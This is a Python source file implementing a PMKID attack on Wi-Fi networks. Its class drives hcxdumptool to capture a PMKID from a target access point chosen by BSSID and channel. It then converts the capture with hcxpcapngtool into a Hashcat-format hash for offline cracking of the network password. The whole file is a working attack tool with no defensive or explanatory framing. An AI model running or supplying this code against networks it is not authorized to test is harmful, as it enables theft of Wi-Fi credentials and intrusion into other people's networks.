"""PMKID attack implementation."""

import subprocess
import os
import time
from rich.console import Console

console = Console()

class PMKIDAttack:
    def __init__(self, interface):
        self.interface = interface
        self.capture_file = "pmkid_capture.pcapng"
        self.hash_file = "pmkid.22000"
    
    def execute(self, target):
        """Execute PMKID attack."""
        console.print("[bold cyan]Executing PMKID Attack...[/bold cyan]")
        
        # Step 1: Capture PMKID
        console.print("[yellow]Capturing PMKID from router...[/yellow]")
        if not self._capture_pmkid(target):
            console.print("[red]Failed to capture PMKID[/red]")
            return None
        
        console.print("[green]✓ PMKID captured successfully[/green]")
        
        # Step 2: Convert to Hashcat format
        console.print("[yellow]Converting to Hashcat format...[/yellow]")
        if not self._convert_to_hashcat():
            console.print("[red]Failed to convert capture file[/red]")
            return None
        
        console.print("[green]✓ Converted to Hashcat format[/green]")
        
        return self.hash_file
    
    def _capture_pmkid(self, target, timeout=60):
        """Capture PMKID from the target AP."""
        bssid = target['bssid']
        channel = target['channel']
        
        try:
            # Use hcxdumptool to capture PMKID
            cmd = [
                'timeout', str(timeout),
                'hcxdumptool',
                '-i', self.interface,
                '-o', self.capture_file,
                '--enable_status=1',
                '--filterlist_ap', bssid,
                '--filtermode=2'
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Check if capture file exists and has content
            if os.path.exists(self.capture_file) and os.path.getsize(self.capture_file) > 0:
                return True
            
            return False
            
        except Exception as e:
            console.print(f"[red]Error during PMKID capture: {e}[/red]")
            return False
    
    def _convert_to_hashcat(self):
        """Convert capture file to Hashcat format."""
        try:
            cmd = [
                'hcxpcapngtool',
                '-o', self.hash_file,
                self.capture_file
            ]
            
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Check if hash file was created
            if os.path.exists(self.hash_file) and os.path.getsize(self.hash_file) > 0:
                return True
            
            return False
            
        except Exception as e:
            console.print(f"[red]Error converting to Hashcat format: {e}[/red]")
            return False
    
    def cleanup(self):
        """Clean up temporary files."""
        for file in [self.capture_file, self.hash_file]:
            if os.path.exists(file):
                try:
                    os.remove(file)
                except:
                    pass
